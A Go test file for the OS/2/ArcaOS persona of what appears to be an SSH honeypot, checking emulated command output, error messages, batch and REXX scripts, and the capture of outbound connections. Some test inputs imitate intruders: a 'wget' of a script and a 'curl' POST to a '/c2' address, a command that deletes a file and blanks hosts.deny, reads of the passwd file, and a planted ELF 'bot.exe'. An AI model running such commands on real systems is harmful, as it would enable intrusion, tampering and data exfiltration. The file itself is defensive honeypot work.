package arcaos

import (
	"bytes"
	"io"
	"strings"
	"testing"

	"github.com/tstromberg/confuSSHion/pkg/env"
	"github.com/tstromberg/confuSSHion/pkg/vfs"
)

func newTestEnv(t *testing.T) (*Env, *vfs.FS) {
	t.Helper()
	e, err := New(nil, Config{})
	if err != nil {
		t.Fatalf("New: %v", err)
	}
	return e, &vfs.FS{Base: e.Base, Over: vfs.NewOverlay(nil), User: "root", Group: "root"}
}

// run executes cmd as an SSH exec request would.
func run(t *testing.T, e *Env, fsys *vfs.FS, cmd string) (stdout, stderr string, code int) {
	t.Helper()
	var out, errOut bytes.Buffer
	code = e.RunExec(t.Context(), env.ExecRequest{
		FS: fsys, Home: "/root", Cmd: cmd, Stdin: strings.NewReader(""), Stdout: &out, Stderr: &errOut,
	})
	return out.String(), errOut.String(), code
}

func TestIdentity(t *testing.T) {
	e, _ := newTestEnv(t)
	info := e.Info()
	if info.Name != "arcaos" || info.OSDisplayName != "ArcaOS 5.1.2" || !info.SupportsTelnet() {
		t.Errorf("Info = %+v", info)
	}
	if got := e.Prompt("root", "/"); got != `[C:\]` {
		t.Errorf("Prompt(/) = %q", got)
	}
	if got := e.Prompt("root", "/home/operator"); got != `[C:\home\operator]` {
		t.Errorf("Prompt(/home/operator) = %q", got)
	}
	if u, ok := e.LookupPersonaUser("OPERATOR"); !ok || u.Home != "/home/operator" || u.Shell != osShell {
		t.Errorf("LookupPersonaUser(OPERATOR) = %+v, %v", u, ok)
	}
	if msg := e.CheckELF([]byte("\x7fELF\x02\x01"), "./x"); !strings.Contains(msg, "cannot execute binary file") {
		t.Errorf("CheckELF(ELF) = %q", msg)
	}
	if msg := e.CheckELF(lxHeader, "x.exe"); msg != "" {
		t.Errorf("CheckELF(LX) = %q", msg)
	}
}

func TestCommands(t *testing.T) {
	e, fsys := newTestEnv(t)
	for _, tt := range []struct{ cmd, want string }{
		{"ver", "\r\nThe Operating System/2 Version is 4.50\r\n"},
		{"ver /r", "Revision 14.203_SMP"},
		{"syslevel", "C:\\OS2\\INSTALL\\SYSLEVEL.OS2\r\n     OS/2 Warp 4 Base Operating System\r\n     Version 4.52     Component ID 5639A6100"},
		{"syslevel", "Current CSD level: WR_8709"},
		{"vol", " The volume label in drive C is ARCAOS."},
		{"dir c:\\", " Directory of C:\\\r\n"},
		{"dir c:\\", " CONFIG.SYS\r\n"},
		{"dir \\os2", "<DIR>          0  .\r\n"},
		{"dir \\os2\\*.exe", "PSTAT.EXE\r\n"},
		{"dir /b \\mptn\\etc", "INETD.LST\r\n"},
		{"type c:\\config.sys", "PROTSHELL=C:\\OS2\\PMSHELL.EXE\r\n"},
		{"TYPE C:\\Startup.Cmd", "DETACH C:\\usr\\sbin\\sshd.exe"},
		{"type \\mptn\\etc\\hosts", "warpgw01.plant.internal"},
		{"cd \\TCPIP\\bin && cd", "C:\\TCPIP\\BIN\r\n"},
		{"cd\\os2&cd", "C:\\OS2\r\n"},
		{"set", "UNIXROOT=C:\r\n"},
		{"set FOO=bar& set", "FOO=bar\r\n"},
		{"set FOO=bar & echo %foo%", "%foo%\r\n"}, // expanded when the line is read, as CMD.EXE does
		{"echo hello> \\var\\temp\\x.txt& type \\VAR\\TEMP\\X.TXT", "hello\r\n"},
		{"path", "PATH=C:\\OS2;"},
		{"echo", "ECHO is on.\r\n"},
		{"echo.", "\r\n"},
		{"pstat", "C:\\usr\\sbin\\sshd.exe"},
		{"pstat", "C:\\TCPIP\\BIN\\INETD.EXE"},
		{"pstat", "C:\\TCPIP\\BIN\\TELNETD.EXE"},
		{"pstat", "C:\\OS2\\PMSHELL.EXE"},
		{"ifconfig lan0", "inet 10.42.8.20 netmask 0xffffff00 broadcast 10.42.8.255"},
		{"netstat", "telnet..23"},
		{"netstat -r", "default            10.42.8.1"},
		{"hostname", "warpgw01\r\n"},
		{"arp -a", "10.42.8.1"},
		{"uname -a", "OS/2 warpgw01 1 2.45 i386 OS/2\n"},
		{"uname -s", "OS/2\n"},
		{"id", "uid=0(root) gid=0(root)"},
		{"whoami", "root\n"},
		{"ls /usr/bin", "wget.exe"},
		{"ls C:\\etc\\ssh", "sshd_config"},
		{"cat C:\\etc\\passwd", "operator:x:1000:100:Plant Operations:/home/operator:/OS2/CMD.EXE"},
		{"ps -ef", `C:\TCPIP\BIN\INETD.EXE`},
		{"ps -ef", `C:\OS2\PMSHELL.EXE`},
		{"bash -c 'uname; echo $OSTYPE'", "OS/2\nos2\n"},
		{"sh -c \"cd /etc && ls ssh\"", "sshd_config"},
		{"type \\etc\\passwd | grep jkrueger", "jkrueger:x:1001"},
		{"cmd /c ver", "The Operating System/2 Version is 4.50"},
		{"detach C:\\PROGRAMS\\HOSTLINK\\HOSTLINK.EXE", "The Process Identification Number is "},
	} {
		got, stderr, code := run(t, e, fsys, tt.cmd)
		if code != 0 || !strings.Contains(got, tt.want) {
			t.Errorf("%s = %d %q %q, want %q", tt.cmd, code, got, stderr, tt.want)
		}
	}
}

func TestErrors(t *testing.T) {
	e, fsys := newTestEnv(t)
	for _, tt := range []struct {
		cmd, want string
		code      int
	}{
		{"ipconfig", "SYS1041: The name ipconfig is not recognized as an internal or external command, operable program or batch file.\r\n", 1},
		{"crontab -l", "SYS1041: The name crontab is not recognized as an internal or external command, operable program or batch file.\r\n", 1},
		{"rm -rf /tmp/secure.sh; echo > /etc/hosts.deny;", "SYS0003: The system cannot find the path specified.\r\n", 1},
		{"cd \\nosuch", "SYS0003: The system cannot find the path specified.\r\n", 1},
		{"type nosuch.txt", "SYS0002: The system cannot find the file specified.\r\n", 1},
		{"dir \\nosuch.*", "SYS0002: The system cannot find the file specified.\r\n", 1},
		{"d:", "SYS0015: The system cannot find the drive specified.\r\n", 1},
		{"md \\OS2", "SYS0005: Access is denied.\r\n", 1},
		{"rd \\OS2", "SYS0016: The directory cannot be removed.\r\n", 1},
		{"nosuch && echo no", "SYS1041: The name nosuch", 1},
		{"bash -c nosuch", "bash: nosuch: command not found\n", 127},
	} {
		_, stderr, code := run(t, e, fsys, tt.cmd)
		if code != tt.code || !strings.Contains(stderr, tt.want) {
			t.Errorf("%s = %d %q, want %d %q", tt.cmd, code, stderr, tt.code, tt.want)
		}
	}
	if got, _, _ := run(t, e, fsys, "nosuch || echo fallback"); got != "fallback\r\n" {
		t.Errorf("|| fallback = %q", got)
	}
}

func TestFilesAndScripts(t *testing.T) {
	e, fsys := newTestEnv(t)
	steps := []struct{ cmd, want string }{
		{"md \\var\\temp\\work", ""},
		{"cd \\VAR\\TEMP\\WORK & echo @echo off> RUN.CMD & echo echo batch says %1 %%1>> run.cmd", ""},
		{"cd \\var\\temp\\work & run hi", "batch says hi %1\r\n"},
		{"echo /* REXX */> \\var\\temp\\r.cmd & echo say 'from rexx' >> \\var\\temp\\r.cmd & " +
			"echo 'echo via cmd' >> \\var\\temp\\r.cmd & \\var\\temp\\r", "from rexx\r\nvia cmd\r\n"},
		{"copy \\config.sys \\var\\temp\\work", "        1 file(s) copied.\r\n"},
		{"ren \\var\\temp\\work\\config.sys cfg.bak & dir /b \\var\\temp\\work", "cfg.bak\r\n"},
		{"del \\var\\temp\\work\\*.bak & dir /b \\var\\temp\\work", "RUN.CMD\r\n"},
	}
	for _, st := range steps {
		got, stderr, code := run(t, e, fsys, st.cmd)
		if code != 0 || !strings.Contains(got, st.want) {
			t.Errorf("%s = %d %q %q, want %q", st.cmd, code, got, stderr, st.want)
		}
	}
	if _, err := fsys.Stat("/var/temp/work/cfg.bak"); err == nil {
		t.Errorf("del left cfg.bak")
	}
}

// TestTransfers checks that the RPM wget and curl are the shared transfer
// commands, which save downloads with their source URL for capture, and
// that outbound clients are recorded.
func TestTransfers(t *testing.T) {
	e, fsys := newTestEnv(t)
	var tools []string
	e.OnOutbound = func(tool string, args []string) { tools = append(tools, tool+" "+strings.Join(args, " ")) }
	if _, stderr, code := run(t, e, fsys, "wget http://203.0.113.9/x.sh"); code != 4 ||
		!strings.Contains(stderr, "Connecting to 203.0.113.9... failed: Connection timed out.") {
		t.Errorf("wget = %d %q", code, stderr)
	}
	run(t, e, fsys, `curl -X POST -d "k=v" http://203.0.113.9/c2`)
	run(t, e, fsys, "ftp 203.0.113.9")
	want := []string{"curl-post -X POST -d k=v http://203.0.113.9/c2", "ftp 203.0.113.9"}
	if strings.Join(tools, "|") != strings.Join(want, "|") {
		t.Errorf("outbound = %q, want %q", tools, want)
	}
}

func TestLinuxBinaryRefused(t *testing.T) {
	e, fsys := newTestEnv(t)
	if err := fsys.WriteFile("/var/temp/bot.exe", []byte("\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x02\x00\x3e\x00"), 0o755, false); err != nil {
		t.Fatal(err)
	}
	if _, stderr, code := run(t, e, fsys, `C:\var\temp\bot.exe`); code != 191 || !strings.Contains(stderr, "SYS0191") {
		t.Errorf("ELF via CMD = %d %q", code, stderr)
	}
	if _, stderr, code := run(t, e, fsys, "bash -c /var/temp/bot.exe"); code != 126 || !strings.Contains(stderr, "Exec format error") {
		t.Errorf("ELF via bash = %d %q", code, stderr)
	}
	if got, _, _ := run(t, e, fsys, `C:\PROGRAMS\HOSTLINK\HOSTLINK.EXE & pstat`); strings.Count(got, "HOSTLINK.EXE") < 2 {
		t.Errorf("started OS/2 program missing from pstat:\n%s", got)
	}
}

func TestInteractive(t *testing.T) {
	e, fsys := newTestEnv(t)
	var out bytes.Buffer
	rw := struct {
		io.Reader
		io.Writer
	}{strings.NewReader("cd \\os2\rver\rbash\runame -o\rexit\rexit\r"), &out}
	var cmds []string
	e.RunInteractive(t.Context(), fsys, "/root", rw, nil, func(cmd, _ string, _ int) { cmds = append(cmds, cmd) }, nil)
	got := out.String()
	for _, want := range []string{`[C:\root]`, `[C:\OS2]`, "The Operating System/2 Version is 4.50", "bash-4.4# ", "OS/2\r\n"} {
		if !strings.Contains(got, want) {
			t.Errorf("session output missing %q:\n%q", want, got)
		}
	}
	if want := []string{`cd \os2`, "ver", "uname -o", "bash", "exit"}; !equalSet(cmds, want) {
		t.Errorf("recorded commands = %q, want %q", cmds, want)
	}
}

func equalSet(a, b []string) bool {
	seen := map[string]bool{}
	for _, s := range a {
		seen[s] = true
	}
	for _, s := range b {
		if !seen[s] {
			return false
		}
	}
	return true
}

func TestNestedShellRequestOrderAndPrompts(t *testing.T) {
	e, fsys := newTestEnv(t)
	var out bytes.Buffer
	rw := struct {
		io.Reader
		io.Writer
	}{strings.NewReader("enable\rsh\rlinuxshell\rping ;sh\r/bin/busybox\rexit\rexit\rexit\r"), &out}
	var started, completed []string
	e.RunInteractive(t.Context(), fsys, "/root", rw,
		func(cmd string) { started = append(started, cmd) },
		func(cmd, _ string, _ int) { completed = append(completed, cmd) }, nil)
	if strings.Join(started, "\n") != strings.Join(completed, "\n") {
		t.Fatalf("command order differs: started=%q recorded=%q", started, completed)
	}
	if strings.Contains(out.String(), `\s-\v\$`) {
		t.Fatalf("unexpanded prompt: %q", out.String())
	}
	for _, want := range []string{"bash-4.4# ", "sh-4.4# ", "sh: /bin/busybox: No such file or directory"} {
		if !strings.Contains(out.String(), want) {
			t.Errorf("missing %q in %q", want, out.String())
		}
	}
}
